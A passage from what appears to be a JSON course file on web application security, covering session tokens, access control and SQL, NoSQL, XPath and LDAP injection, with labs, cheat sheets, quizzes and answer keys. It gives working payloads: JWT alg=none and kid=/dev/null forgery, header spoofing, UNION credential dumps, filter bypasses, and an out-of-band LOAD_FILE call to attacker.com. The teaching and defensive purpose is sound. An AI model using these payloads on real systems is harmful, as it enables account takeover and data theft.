      "lab": "auth",
      "label": "Launch Auth Enum Lab"
    },
    "cheatSheet": [
      {
        "title": "User Enumeration",
        "probe": "Invalid user vs wrong pass",
        "payload": "Compare HTTP status, body text, and response time",
        "defense": "Uniform 401 message + dummy bcrypt hash on unknown users."
      },
      {
        "title": "Rate Limit Bypass",
        "probe": "X-Forwarded-For: 127.0.0.1",
        "payload": "Rotate X-Forwarded-For or test /api/mobile/login",
        "defense": "Throttle per account + real client IP on all auth routes."
      },
      {
        "title": "Reset OTP & Timing",
        "probe": "4-digit OTP / ~60-240ms timing delta",
        "payload": "Brute-force unthrottled OTP on /reset or compare login latency (nobody vs admin)",
        "defense": "Run dummy hash on missing users + enforce strict per-account OTP lockout."
      }
    ]
  },
  {
    "id": "ch7",
    "number": 7,
    "title": "Chapter 7: Attacking Session Management",
    "subtitle": "Token Predictability, Session Fixation & Hijacking",
    "icon": "fingerprint",
    "category": "Authentication & Sessions",
    "readingTime": "25 min",
    "overview": "Explore how stateless HTTP maintains user state via tokens. Uncover vulnerabilities in token generation (predictability, PRNG flaws), transmission (logs, referer, URLs), termination, and Session Fixation.",
    "sections": [
      {
        "id": "ch7-generation",
        "title": "Weaknesses in Token Generation: Predictability & Cryptography",
        "content": "\n### Anatomy of Session Tokens\n\nBecause HTTP is stateless, the server issues a session token upon successful authentication. This token is the keys to the kingdom: anyone holding the token assumes the identity of that user.\n\n#### Requirements for Secure Tokens\n1. **Cryptographic Randomness**: Generated by a Cryptographically Secure Pseudo-Random Number Generator (CSPRNG, e.g., `/dev/urandom`, `crypto.randomBytes()`).\n2. **High Entropy**: At least 128 bits of entropy (e.g., 32 hexadecimal or 24 Base64 characters) to render brute force computationally infeasible.\n3. **No Embedded Meaning**: Never construct tokens using predictable formulas:\n   * Flawed formula: `MD5(username + timestamp)`\n   * Flawed formula: `base64(user_id:role:counter)`\n\n#### Analysis with Burp Sequencer\n* Security testers collect thousands of consecutive session tokens and run statistical randomness tests:\n  * FIPS 140-2 statistical tests\n  * Shannon Entropy analysis\n  * Bit-level character distribution checks\n",
        "keyTakeaways": [
          "Session tokens must be opaque, cryptographically random, and have at least 128 bits of entropy.",
          "Never embed user data or timestamps without cryptographic signing (e.g., HMAC-SHA256 in JWT)."
        ]
      },
      {
        "id": "ch7-handling",
        "title": "Weaknesses in Token Handling: Fixation & Lifecycle",
        "content": "\n### Session Fixation & Lifecycle Flaws\n\nEven cryptographically unguessable tokens can be exploited if handled insecurely:\n\n#### 1. Session Fixation Attack\n```\nAttacker                      Victim                     Web Server\n   |                            |                            |\n   |--- 1. Get new token X ---->|                            |\n   |                            |                            |\n   |--- 2. Trap victim with X ->|                            |\n   |    (e.g., ?session_id=X)   |                            |\n   |                            |--- 3. Log in with X ------>|\n   |                            |                            | (Server validates user,\n   |                            |                            |  keeps SAME token X!)\n   |                            |                            |\n   |--- 4. Attacker uses X --------------------------------->| (Attacker logged in as Victim!)\n```\n* *Vulnerability*: The server fails to issue a **new session token** upon successful login, continuing to use the pre-authentication token.\n* *Fix*: Always regenerate the session token immediately upon any privilege change or login (`session_regenerate_id(true)`).\n\n#### 2. Session Termination Weaknesses\n* Closing the browser tab does NOT invalidate the session on the server.\n* Defective logout: Deleting the cookie in the client browser, but leaving the session active in the server database/Redis cache.\n* Missing idle timeouts and absolute expiration limits.\n",
        "keyTakeaways": [
          "Always regenerate the session identifier upon successful login to defeat Session Fixation.",
          "Ensure logout explicitly destroys the session record in server-side storage."
        ]
      },
      {
        "id": "ch7-interview-deep-dive",
        "title": "Interview Deep-Dives, Bypasses & Q&A",
        "content": "### Interview Deep-Dives & Real-World Bypasses\n\n\n#### Session Fixation\n\nOccurs when an application accepts a session token provided before login and fails to issue a new, unique token upon authentication. The attacker forces a known token onto the victim and waits for them to log in.\n\n```\n1. Attacker visits site, receives pre-auth session token: SESS_ID=ABC123\n2. Attacker tricks victim into clicking: https://bank.com/?session_id=ABC123\n3. Victim logs in with their credentials.\n4. Vulnerable server authenticates the user but KEEPS session ID ABC123!\n5. Attacker reuses ABC123 and gains access to the victim's account.\n\n// REMEDIATION (Java Servlet):\nrequest.getSession().invalidate();\nHttpSession newSession = request.getSession(true);\n\n// REMEDIATION (PHP):\nsession_regenerate_id(true);\n```\n\n> **Q: What is the single step required to eliminate session fixation? \u2014 A: Regenerate the session identifier immediately upon any privilege transition (login, role elevation, checkout). Invalidate the old token on the server.**",
        "keyTakeaways": [
          "Always destroy the pre-authentication session and issue a brand-new token upon successful login."
        ]
      },
      {
        "id": "ch7-jwt-playbook",
        "title": "Step-by-Step JWT Attack Playbook: alg=none, Weak Secret & kid Path Traversal",
        "content": "\n### Practical JSON Web Token (JWT) Lab Guide\n\nA JWT has three Base64Url parts separated by dots: `Header.Payload.Signature`. Use the **Decoder & JWT** tab to inspect and craft tokens cleanly:\n\n#### 1. Easy Level: The `alg: \"none\"` Signature Stripping Attack\n* **Why It Fails**: Early JWT libraries trusted the `\"alg\"` field sent inside the client's untrusted JWT header. Changing `\"alg\": \"HS256\"` to `\"alg\": \"none\"` tells the verifier that no signature verification is required!\n* **Step-by-Step**:\n  1. Set Header to `{\"alg\":\"none\",\"typ\":\"JWT\"}`.\n  2. Set Payload to `{\"sub\":\"alice\",\"role\":\"admin\"}`.\n  3. Leave the signature empty after the second dot: `<headerB64>.<payloadB64>.`\n\n#### 2. Medium Level: Cracking Weak HS256 Dictionary Secrets\n* When `alg` must be `HS256`, the server computes `HMAC-SHA256(header.payload, SECRET)`. If the developer chose a weak password like `secret123` (or `password`), tools like Hashcat or our **Decoder & JWT** HS256 signer let you verify or re-sign an admin claim (`\"role\":\"admin\"`) with that guessed secret!\n\n#### 3. Hard Level: Key ID (`kid`) Path Traversal to `/dev/null`\n* **Why It Fails**: Many apps read the signing key from disk using a header field called `\"kid\"` (Key ID), e.g., `open(\"/keys/\" + hdr[\"kid\"]).read()`.\n* **How to Exploit**: Point `kid` to an empty system file like `\"../../dev/null\"`! Because `/dev/null` contains zero bytes (`\"\"`), signing `{\"sub\":\"alice\",\"role\":\"admin\"}` using an **empty string key `\"\"`** creates a valid signature!\n\n#### 4. Patched Level: Strict Algorithm Allowlist & Validated `kid`\n* Pin `HS256`/`RS256` on the server (reject `alg=none`), sanitize `kid` strictly (`[a-zA-Z0-9_-]`), and use a long random secret. Unauthorized or tampered tokens return **HTTP 401 Unauthorized**.\n",
        "keyTakeaways": [
          "Test `alg: 'none'` (keep trailing dot), weak HS256 secrets (`secret123`), and `kid: '../../dev/null'` with an empty HMAC key.",
          "Always enforce server-side algorithm allowlists and strong cryptographic secrets."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch7-1",
        "question": "What happens during a Session Fixation attack?",
        "options": [
          "The attacker guesses the victim's password by brute force.",
          "The attacker supplies a known session token to the victim; when the victim logs in, the server retains that same token, allowing the attacker to access the authenticated session.",
          "The attacker floods the server with 100,000 session tokens to cause a crash.",
          "The attacker decrypts the server's SSL certificate."
        ],
        "correctIndex": 1,
        "explanation": "Session Fixation occurs when an application accepts a session token provided before login and fails to issue a new, unique token upon authentication.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch7-2",
        "question": "What is the industry-standard minimum entropy recommended for session identifiers to prevent guessing attacks?",
        "options": [
          "16 bits",
          "32 bits",
          "64 bits",
          "128 bits"
        ],
        "correctIndex": 3,
        "explanation": "A minimum of 128 bits of cryptographic entropy (e.g. 16 raw random bytes or 32 hexadecimal characters) ensures that brute-forcing tokens across the internet is mathematically impossible.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch7-3",
        "question": "Why should session tokens never be transmitted within URL query parameters (e.g., `?sessionid=xyz`)?",
        "options": [
          "URL parameters cannot be read by web browsers.",
          "Tokens in URLs leak through browser history, proxy server logs, web server access logs, and HTTP Referer headers to external websites.",
          "URL parameters are limited to 5 characters.",
          "HTTPS cannot encrypt URL query parameters."
        ],
        "correctIndex": 1,
        "explanation": "URLs are logged in server access logs, browser history, bookmarks, and sent via Referer headers to external links, exposing session tokens to unauthorized parties.",
        "difficulty": "Easy"
      }
    ],
    "level": "Intermediate",
    "topics": [
      {
        "title": "The Need for State",
        "subtopics": [
          "Alternatives to Sessions"
        ]
      },
      {
        "title": "Weaknesses in Token Generation",
        "subtopics": [
          "Meaningful Tokens",
          "Predictable Tokens",
          "Encrypted Tokens"
        ]
      },
      {
        "title": "Weaknesses in Session Token Handling",
        "subtopics": [
          "Disclosure of Tokens on the Network",
          "Disclosure of Tokens in Logs",
          "Vulnerable Mapping of Tokens to Sessions",
          "Vulnerable Session Termination",
          "Client Exposure to Token Hijacking",
          "Liberal Cookie Scope"
        ]
      },
      {
        "title": "Securing Session Management",
        "subtopics": [
          "Generate Strong Tokens",
          "Protect Tokens Throughout Their Life Cycle",
          "Log, Monitor, and Alert"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ],
    "labLink": {
      "lab": "jwt",
      "label": "Launch Live JWT & Session Lab"
    },
    "cheatSheet": [
      {
        "title": "Session Fixation",
        "probe": "Pre-login vs post-login cookie",
        "payload": "Verify session ID changes after login",
        "defense": "Always regenerate session ID upon privilege change."
      },
      {
        "title": "JWT alg:none & kid",
        "probe": "{\"alg\":\"none\"} / kid=../../dev/null",
        "payload": "Set role='admin', alg='none' (empty sig) OR crack secret123 / sign with '' for kid=/dev/null",
        "defense": "Pin HS256/RS256 server-side, whitelist kid chars, reject invalid tokens (401)."
      }
    ]
  },
  {
    "id": "ch8",
    "number": 8,
    "title": "Chapter 8: Attacking Access Controls",
    "subtitle": "Insecure Direct Object References (IDOR) & Privilege Escalation",
    "icon": "shield-check",
    "category": "Authorization",
    "readingTime": "25 min",
    "overview": "Investigate authorization failures: Insecure Direct Object References (IDOR), vertical vs. horizontal privilege escalation, multistep workflow bypasses, static file exposure, and HTTP verb tampering.",
    "sections": [
      {
        "id": "ch8-idor",
        "title": "IDOR: Horizontal & Vertical Privilege Escalation",
        "content": "\n### Broken Object Level Authorization (BOLA / IDOR)\n\nAccess control enforces policy: ensuring users can only perform actions and access data appropriate to their authorization level.\n\n```\nHorizontal Escalation (Same Role, Different Data):\nUser A (ID 1001) ----> Requests /invoice?id=1002 ----> Views User B's Private Invoice!\n\nVertical Escalation (Lower Role to Higher Role):\nRegular User    ----> Requests /admin/delete_user?id=5 ----> Deletes User Without Admin Role!\n```\n\n#### Why IDOR Vulnerabilities are Ubiquitous\n1. **Developer Assumption**: Developers assume that because the UI does not show links to other users' data, users will never request those IDs.\n2. **Lack of Contextual Check**:\n```python\n# Vulnerable Code: Checks IF user is logged in, but not WHO owns the document\n@app.route('/document/<doc_id>')\n@login_required\ndef get_doc(doc_id):\n    return db.query(\"SELECT * FROM docs WHERE id = ?\", doc_id) # VULNERABLE!\n\n# Secure Code: Enforces tenancy and ownership check\n@app.route('/document/<doc_id>')\n@login_required\ndef get_doc_secure(doc_id):\n    doc = db.query(\"SELECT * FROM docs WHERE id = ? AND owner_id = ?\", doc_id, current_user.id)\n    if not doc:\n        abort(404)\n    return doc\n```\n",
        "keyTakeaways": [
          "Never trust client-supplied resource identifiers without validating ownership against the active session.",
          "Prefer random, unguessable UUIDs (v4) over sequential integers, while still maintaining strict authorization checks."
        ]
      },
      {
        "id": "ch8-methods",
        "title": "Testing Access Controls: Multi-Step & HTTP Method Tampering",
        "content": "\n### Advanced Access Control Bypass Techniques\n\n#### 1. Multistep Process Bypasses\n* A wizard has 3 steps: \n  * Step 1: `/apply`\n  * Step 2: `/run_credit_check` (Requires approval)\n  * Step 3: `/disburse_funds`\n* *Flaw*: An attacker skips Step 2 and sends an HTTP POST directly to Step 3. If Step 3 does not verify that Step 2 was completed and approved, funds are disbursed!\n\n#### 2. HTTP Method Tampering (Verb Tampering)\n* Many frameworks configure security rules based on HTTP methods:\n```xml\n<!-- Vulnerable web.xml configuration -->\n<security-constraint>\n  <web-resource-collection>\n    <url-pattern>/admin/*</url-pattern>\n    <http-method>GET</http-method>\n    <http-method>POST</http-method>\n  </web-resource-collection>\n  <auth-constraint><role-name>ADMIN</role-name></auth-constraint>\n</security-constraint>\n```\n* *Attack*: Send `HEAD`, `PUT`, `OPTIONS`, or a custom verb `TRACK /admin/users`. The security filter skips the rule, but the application container handles the request!\n",
        "keyTakeaways": [
          "Ensure multi-step business logic validates state transitions on every request.",
          "Apply access control rules globally by default, not by enumerating allowed HTTP methods."
        ]
      },
      {
        "id": "ch8-interview-deep-dive",
        "title": "Interview Deep-Dives, Bypasses & Q&A",
        "content": "### Interview Deep-Dives & Real-World Bypasses\n\n\n#### Identifier-Based Functions\n\nInsecure Direct Object Reference (IDOR) happens when an application exposes a reference to an internal object (e.g. database record ID) in user input and fails to verify that the requesting session owns that object.\n\n```\n# VULNERABLE REQUEST:\nGET /api/documents/1094 HTTP/1.1\nCookie: session=USER_ALICE\n\n# VULNERABLE BACKEND CODE:\n@app.route('/api/documents/<doc_id>')\ndef get_doc(doc_id):\n    # Only checks if record exists, NOT if current_user is the owner!\n    return db.query(\"SELECT * FROM documents WHERE id = %s\", (doc_id,))\n\n# SECURE BACKEND CODE:\n@app.route('/api/documents/<doc_id>')\ndef get_doc_secure(doc_id):\n    doc = db.query(\n        \"SELECT * FROM documents WHERE id = %s AND tenant_id = %s AND owner_id = %s\",\n        (doc_id, current_user.tenant_id, current_user.id)\n    )\n    if not doc:\n        abort(404) # Return 404 to avoid leaking existence\n    return jsonify(doc)\n```\n\n> **Q: In an IDOR fix, why is returning 404 better than 403 Forbidden? \u2014 A: Returning 403 confirms the resource exists (allowing ID enumeration). Returning 404 conceals object existence entirely from unauthorized callers.**",
        "keyTakeaways": [
          "Enforce object ownership checks inside the database query using session identity, never trusting client parameters."
        ]
      },
      {
        "id": "ch8-lab-playbook",
        "title": "Step-by-Step Lab Playbook: Easy, Medium (Header Spoof) & Hard (Token Forge)",
        "content": "\n### Practical Access Control Testing: From Numeric IDs to Forged Tokens\n\nModern apps try several layers of defense before getting access control right. Here is how each weakness works in plain English and how to test it step by step:\n\n#### 1. Easy Level: Numeric & Prefixed Object IDs\n* Developers often expose direct IDs in parameters like `id=2` or formatted document IDs like `DOC-1002` (where `DOC-1004` maps to internal user `4`).\n* If your session belongs to Alice (`id=2`), simply incrementing or changing the target ID to `3`, `4`, or `DOC-1004` reads Bob's or Charlie's records (emails and secret API keys) whenever the server forgets `AND owner_id = current_user.id`.\n\n#### 2. Medium Level: HTTP Identity Header Spoofing (`X-User-Id`)\n* **Why It Fails**: Instead of reading your verified server session cookie, a microservice or API trusts a client-controlled HTTP header such as `X-User-Id`, `X-Forwarded-User`, or `X-Original-User`.\n* **How to Exploit**: Keep requesting the admin record (`id=1`), and set header `X-User-Id: 1` in the request! Because any browser, cURL command, or proxy (Burp Suite) can change HTTP headers freely, the server assumes you are the administrator.\n\n#### 3. Hard Level: Unsigned Base64 Role Tokens\n* **Why It Fails**: Some apps pass user identity inside a Base64-encoded JSON blob in a query parameter, cookie, or `token` field — for example:\n  * `eyJ1c2VyIjoiYWxpY2UiLCJyb2xlIjoidXNlciJ9` decodes to `{\"user\":\"alice\",\"role\":\"user\"}`.\n* Because there is **no cryptographic signature (no HMAC or RSA verification)** checking whether the JSON was modified, it is only encoded, not protected!\n* **How to Forge**:\n  1. Decode the Base64 token using the **Decoder & JWT** tab.\n  2. Change `\"role\":\"user\"` to `\"role\":\"admin\"`: `{\"user\":\"alice\",\"role\":\"admin\"}`.\n  3. Re-encode to Base64 (`eyJ1c2VyIjoiYWxpY2UiLCJyb2xlIjoiYWRtaW4ifQ==`) and send it with `id=1`.\n\n#### 4. Patched Level: Strict Server-Side Session Ownership\n* A properly patched endpoint ignores client headers and unsigned tokens, reads `current_user.id` strictly from the verified server session, and denies Alice (`id=2`) access to `id=1` or `id=3` with **HTTP 403 Forbidden** (or **404 Not Found** to prevent ID enumeration).\n",
        "keyTakeaways": [
          "Never trust client headers (`X-User-Id`) or unsigned Base64 JSON blobs for identity or roles.",
          "Both numeric (`3`) and prefixed (`DOC-1004`) IDs are vulnerable if ownership is not verified server-side.",
          "When patched, unauthorized object requests must return HTTP 403 Forbidden or 404 Not Found."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch8-1",
        "question": "What is the core flaw in an Insecure Direct Object Reference (IDOR) vulnerability?",
        "options": [
          "The database password is leaked in the response.",
          "The application references an internal object (e.g. database ID, file path) directly in user input without verifying whether the requesting user is authorized to access that specific object.",
          "The web application uses HTTPS version 1.0.",
          "The session cookie lacks the HttpOnly attribute."
        ],
        "correctIndex": 1,
        "explanation": "IDOR occurs when an application provides direct access to objects based on user-supplied input without performing contextual authorization checks to verify ownership.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch8-2",
        "question": "What is the difference between Horizontal and Vertical Privilege Escalation?",
        "options": [
          "Horizontal affects desktop browsers; Vertical affects mobile browsers.",
          "Horizontal escalation allows an attacker to access data belonging to other users with the same privilege level; Vertical escalation allows an attacker to gain higher privilege levels (e.g. user to admin).",
          "Horizontal escalation is a database flaw; Vertical is a network flaw.",
          "There is no difference."
        ],
        "correctIndex": 1,
        "explanation": "Horizontal privilege escalation involves accessing resources of peers at the same role level. Vertical privilege escalation involves gaining higher permissions, such as elevating from regular user to administrator.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch8-3",
        "question": "How can an attacker exploit HTTP Method Tampering when an access rule only restricts 'POST /admin/createUser'?",
        "options": [
          "By sending the same request using GET, PUT, or HEAD, which might trigger the backend action while bypassing the method-specific filter.",
          "By changing the User-Agent to Googlebot.",
          "By adding a second Host header.",
          "By encoding the username in Base64."
        ],
        "correctIndex": 0,
        "explanation": "If access control filters only restrict explicit methods (like POST), submitting the request with GET, PUT, or other verbs may bypass the security filter if the backend router handles alternate verbs.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch8-code-1",
        "question": "Code review: `app.get('/api/invoice/:id', auth, (req, res) => res.json(db.getInvoice(req.params.id)))`. What is the exact flaw?",
        "options": [
          "Missing HTTPS enforcement",
          "Broken Object Level Authorization (IDOR): it checks authentication (`auth`), but never verifies `invoice.userId === req.user.id`",
          "Missing JSON content-type header",
          "Weak password policy"
        ],
        "correctIndex": 1,
        "explanation": "Authentication alone only proves the caller is logged in. Without verifying ownership of `:id`, any logged-in user can read every other user's invoices.",
        "difficulty": "Easy"
      }
    ],
    "level": "Intermediate",
    "topics": [
      {
        "title": "Common Vulnerabilities",
        "subtopics": [
          "Completely Unprotected Functionality",
          "Identifier-Based Functions",
          "Multistage Functions",
          "Static Files",
          "Platform Misconfiguration",
          "Insecure Access Control Methods"
        ]
      },
      {
        "title": "Attacking Access Controls",
        "subtopics": [
          "Testing with Different User Accounts",
          "Testing Multistage Processes",
          "Testing with Limited Access",
          "Testing Direct Access to Methods",
          "Testing Controls Over Static Resources",
          "Testing Restrictions on HTTP Methods"
        ]
      },
      {
        "title": "Securing Access Controls",
        "subtopics": [
          "A Multilayered Privilege Model"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ],
    "labLink": {
      "lab": "idor",
      "label": "Launch IDOR / BOLA Lab"
    },
    "cheatSheet": [
      {
        "title": "Horizontal IDOR",
        "probe": "GET /api/lab/idor?id=1",
        "payload": "Swap id=1 -> id=2 while authenticated as user 1",
        "defense": "Verify resource.owner_id == session.user_id on every request."
      },
      {
        "title": "Verb Tampering",
        "probe": "POST /admin/delete",
        "payload": "Try GET, HEAD, PUT, PATCH with X-HTTP-Method-Override",
        "defense": "Apply authz checks in centralized middleware for all methods."
      },
      {
        "title": "Header & Token Spoof",
        "probe": "X-User-Id: 2 / Base64 token",
        "payload": "Header X-User-Id: 1 or Base64({\"user\":\"alice\",\"role\":\"admin\"})",
        "defense": "Read user identity only from signed server session / verified JWT (expect 403/404)."
      }
    ]
  },
  {
    "id": "ch9",
    "number": 9,
    "title": "Chapter 9: Attacking Data Stores",
    "subtitle": "SQL Injection, NoSQL, XPath & LDAP Injection",
    "icon": "database",
    "category": "Server-Side Injections",
    "readingTime": "35 min",
    "overview": "Comprehensive breakdown of data store injection attacks: classic SQL injection (Error-based, UNION-based, Blind boolean & time-based), Second-Order SQLi, NoSQL (MongoDB), XPath, and LDAP injection.",
    "sections": [
      {
        "id": "ch9-sqli",
        "title": "SQL Injection: Basic to Advanced Exploitation",
        "content": "\n### SQL Injection (SQLi) Mechanics\n\nSQL injection occurs when untrusted user data is concatenated directly into a dynamic database query string, allowing user input to break out of data context into command context.\n\n```sql\n-- Vulnerable Login Query\nSELECT * FROM users WHERE username = 'USER_INPUT' AND password = 'PASSWORD_INPUT';\n\n-- Attacker Input in Username:\nadmin' --\n\n-- Resulting Executed Query:\nSELECT * FROM users WHERE username = 'admin' --' AND password = '...';\n-- The rest of the query is commented out! Attacker logs in as admin without a password!\n```\n\n#### The Four SQL Injection Modalities\n1. **In-Band (UNION-Based)**:\n   * The attacker appends a `UNION SELECT` statement to combine results from another table into the application's rendered output.\n   * *Step 1*: Determine column count: `' ORDER BY 1--`, `' ORDER BY 2--` until error.\n   * *Step 2*: Determine compatible data types: `' UNION SELECT 'a', NULL, 1--`.\n   * *Step 3*: Extract data: `' UNION SELECT username, password, NULL FROM users--`.\n2. **Error-Based**:\n   * Forcing database runtime errors that dump database strings into the error output (e.g., `EXTRACTVALUE()`, `CONVERT()`).\n3. **Inferential / Blind (Boolean & Time-Based)**:\n   * No data or errors are displayed.\n   * *Boolean*: Probing conditions (`AND SUBSTRING(password,1,1)='a'`) and observing differences in page response (e.g., 'Welcome back' vs. 'User not found').\n   * *Time-Based*: Forcing delay functions (`pg_sleep(5)`, `WAITFOR DELAY '0:0:5'`, `SLEEP(5)`) to infer characters bit-by-bit.\n4. **Out-of-Band (OAST)**:\n   * Forcing the database to initiate DNS or HTTP requests to an attacker-controlled server (e.g., `LOAD_FILE('\\\\attacker.com\\share')`).\n",
        "keyTakeaways": [
          "Parameterized queries (Prepared Statements) completely eliminate SQL injection regardless of user input characters.",
          "Blind SQLi can always extract full databases; it only requires automated tooling like sqlmap or custom Python scripts."
        ]
      },
      {
        "id": "ch9-nosql-xpath-ldap",
        "title": "NoSQL, XPath & LDAP Injection",
        "content": "\n### Beyond SQL: Alternative Data Store Injections\n\n#### 1. NoSQL Injection (MongoDB)\n* Many modern apps use document stores (MongoDB, CouchDB).\n* If raw JSON or query parameters are parsed directly into queries without type validation:\n```json\n// Attacker submits JSON payload:\n{\"username\": {\"$gt\": \"\"}, \"password\": {\"$gt\": \"\"}}\n\n// MongoDB query:\ndb.users.find({username: {$gt: \"\"}, password: {$gt: \"\"}})\n// Matches the first user in the database because any non-empty string is greater than \"\"!\n```\n\n#### 2. XPath Injection\n* Used to query structured XML databases:\n```xpath\n// User query:\n//users/user[username/text()='USER_INPUT' and password/text()='PASSWORD_INPUT']\n\n// Payload:\n' or '1'='1\n// Subverts XML traversal logic and bypasses authentication.\n```\n\n#### 3. LDAP Injection\n* Used in corporate directories (Active Directory, OpenLDAP):\n* Payload: `admin*)(|(password=*))` breaks LDAP filter syntax `(&(uid=admin*)(|(password=*)))`.\n",
        "keyTakeaways": [
          "NoSQL, XPath, and LDAP are just as vulnerable to query delimiter injection as relational SQL.",
          "Always sanitize or use type-safe query builders."
        ]
      },
      {
        "id": "ch9-interview-deep-dive",
        "title": "Interview Deep-Dives, Bypasses & Q&A",
        "content": "### Interview Deep-Dives & Real-World Bypasses\n\n\n#### The UNION Operator\n\nThe UNION operator combines results from multiple SELECT queries into a single HTTP response. In pentests and technical interviews, exploiting UNION requires two strict criteria: matching column counts and compatible data types.\n\n```\n-- Step 1: Discover Column Count using ORDER BY\n' ORDER BY 1--\n' ORDER BY 2--\n' ORDER BY 3-- (Fails with error -> exactly 2 columns exist)\n\n-- Step 2: Determine Which Columns Accept Text (Strings)\n' UNION SELECT 'test', NULL--\n' UNION SELECT NULL, 'test'--\n\n-- Step 3: Extract Schema and Credentials\n' UNION SELECT table_name, column_name FROM information_schema.columns WHERE table_schema=database()--\n' UNION SELECT username, password FROM users--\n```\n\n> **Q: How do you exploit UNION SQLi if column types don't match? \u2014 A: Inject NULL in non-compatible slots. SQL engines allow NULL for any data type. Gradually replace one NULL at a time with test strings to locate reflective string slots.**\n\n#### Bypassing Filters\n\nWeb application firewalls (WAFs) and ad-hoc filters frequently block whitespace or quotes. Interviewers often ask how to extract data when spaces, quotes, or keywords like SELECT are prohibited.\n\n```\n-- Space Filter Bypasses\nSELECT/*comment*/column/**/FROM/**/users\nSELECT(column)FROM(users)WHERE(id=1)\n\n-- Quote Filter Bypasses (Hex encoding & CHAR functions)\nSELECT * FROM users WHERE username = 0x61646d696e -- ('admin' in hex)\nSELECT * FROM users WHERE username = CHAR(97,100,109,105,110)\n\n-- Keyword Stripping Bypass (non-recursive strip)\nUNIUNIONON SELSELECTECT password FROM users\n```\n\n> **Q: How do you bypass a filter that strips 'SELECT' and single quotes? \u2014 A: Use nested keywords (SELSELECTECT) if the filter runs non-recursively. For strings, use hexadecimal literals (0x61646d696e) or concatenation functions (CHAR) to avoid single quotes.**\n\n#### Second-Order SQL Injection\n\nSecond-order SQL injection occurs when user input is safely stored in a database (e.g., via parameterized INSERT), but later retrieved and concatenated into a dynamic SQL query without parameterization during a background job, profile update, or admin report.\n\n```\n-- Stage 1: Attacker registers with malicious username:\nadmin'--\n\n-- Application stores literal string safely in DB:\nINSERT INTO users (username, password) VALUES (?, ?); -- Parameterized\n\n-- Stage 2: Later, user resets password or admin views profile:\nSELECT * FROM users WHERE username = 'admin'--' AND email = '...';\n-- The payload executes in the second query, resetting the real admin's password!\n```\n\n> **Q: Why do automated DAST scanners routinely miss Second-Order SQLi? \u2014 A: DAST scanners typically monitor the immediate HTTP response of the injection request. Second-order flaws execute in separate workflows, background worker queues, or internal administrative views.**\n\n#### Preventing SQL Injection\n\nPrepared statements (parameterized queries) compile the SQL template first in the database engine, then transmit values in a separate protocol packet. Parameters are treated strictly as data literals, never as executable code.\n\n```\n// Java PreparedStatement (Secure)\nString query = \"SELECT * FROM users WHERE username = ? AND password = ?\";\nPreparedStatement pstmt = conn.prepareStatement(query);\npstmt.setString(1, userInput);\npstmt.setString(2, passInput);\nResultSet rs = pstmt.executeQuery();\n\n// Python psycopg2 (Secure)\ncursor.execute(\"SELECT * FROM users WHERE username = %s AND email = %s\", (user, email))\n```\n\n> **Q: Can stored procedures still be vulnerable to SQL injection? \u2014 A: Yes. If a stored procedure concatenates arguments into an dynamic EXEC() or sp_executesql call internally, it remains completely vulnerable.**",
        "keyTakeaways": [
          "Always match the exact column count of the original query and map data types before requesting sensitive tables.",
          "Never rely on string replacement filters. Always use parameterized queries (prepared statements).",
          "Treat data retrieved from internal databases as untrusted input when constructing downstream queries.",
          "Parameterization is the only complete defense. Input scrubbing and regex blacklists always leave edge-case gaps."
        ]
      },
      {
        "id": "ch9-lab-playbook",
        "title": "Step-by-Step SQLi Playbook: SQLite, Filter Bypasses & Blind Injection",
        "content": "\n### Practical SQL Injection Guide (Easy → Hard → Patched)\n\nLet us break down every SQLi scenario in simple steps so you know the exact thought process behind each payload:\n\n#### 1. Auth Bypass vs. UNION Extraction (Easy)\n* **Auth Bypass**: In a login query (`WHERE username = 'INPUT' AND password = '...'`), entering `admin' -- ` (note the space after `--`!) closes the string with `'`, selects the `admin` user, and turns the password check into an ignored comment.\n* **UNION Column Mapping**: Suppose a product lookup returns 3 columns (`name`, `description`, `category`). Inject `' UNION SELECT username,password,role FROM users-- ` to dump every row in the `users` table into those 3 visible columns! Inspect the returned rows carefully to extract user passwords and admin secrets.\n\n#### 2. Discovering Hidden Tables in SQLite (`sqlite_master`)\n* Different database engines store table schemas differently:\n  * **MySQL / PostgreSQL**: `information_schema.tables`\n  * **SQLite**: **`sqlite_master`** (this is the special built-in metadata table in SQLite!).\n* **Step 1 — List all tables**:\n  ```sql\n  ' UNION SELECT name, sql, type FROM sqlite_master WHERE type='table'-- \n  ```\n* **Step 2 — Dump the hidden table**: Once `sqlite_master` shows a hidden table name (for example `secrets`) and its columns in the `sql` definition, run a second `UNION SELECT` against that hidden table to retrieve secret keys!\n\n#### 3. Medium Filter Bypass (Single Strip Filters)\n* Many developers write naive blacklist code like `input.replace(\"' OR \", \"\").replace(\"--\", \"\")`.\n* Because `replace()` only removes one match and does not run in a loop:\n  * Append a duplicate comment sequence: `admin' -- -- ` (or `' UNION SELECT ... -- -- `). When the filter deletes the first `--`, the second `-- ` stays intact and comments out the rest of the SQL query!\n\n#### 4. Hard Filter Bypass (Spaces & Keywords Stripped)\n* When filters strip spaces AND keywords like `SELECT`, `UNION`, and `OR` (once, case-sensitively or non-recursively):\n  1. **Replace every space with an inline SQL comment `/**/`** — databases treat `/**/` identically to whitespace.\n  2. **Nest stripped keywords inside themselves** (`SELSELECTECT`, `UNIUNIONON`) so after one strip removes the inner keyword, the outer letters collapse into `SELECT` and `UNION`!\n  * Example UNION payload without spaces:\n    ```sql\n    '/**/UNIUNIONON/**/SELSELECTECT/**/username,password,role/**/FROM/**/users/**/WHERE/**/1=1--\n    ```\n  * For Auth Bypass without spaces: `admin'--` works directly because no space is needed before `--` in SQLite!\n\n#### 5. Blind Boolean SQLi & Patched Parameterized Queries\n* **Blind Boolean**: When the page returns zero rows and zero errors (only a Yes/No or Found/Not Found message), inject boolean truth tests:\n  * TRUE condition: `admin' AND 1=1--` (if blocked by uppercase `AND`/`OR` or space filters on Medium/Hard, use lowercase `and` or `/**/and/**/`).\n  * FALSE condition: `admin' AND 1=2--` — comparing the TRUE vs. FALSE response lets you extract secret characters one by one.\n* **Why Patched Stops Everything**: **Parameterized Queries** (also called **Prepared Statements**) use `?` placeholders (e.g., 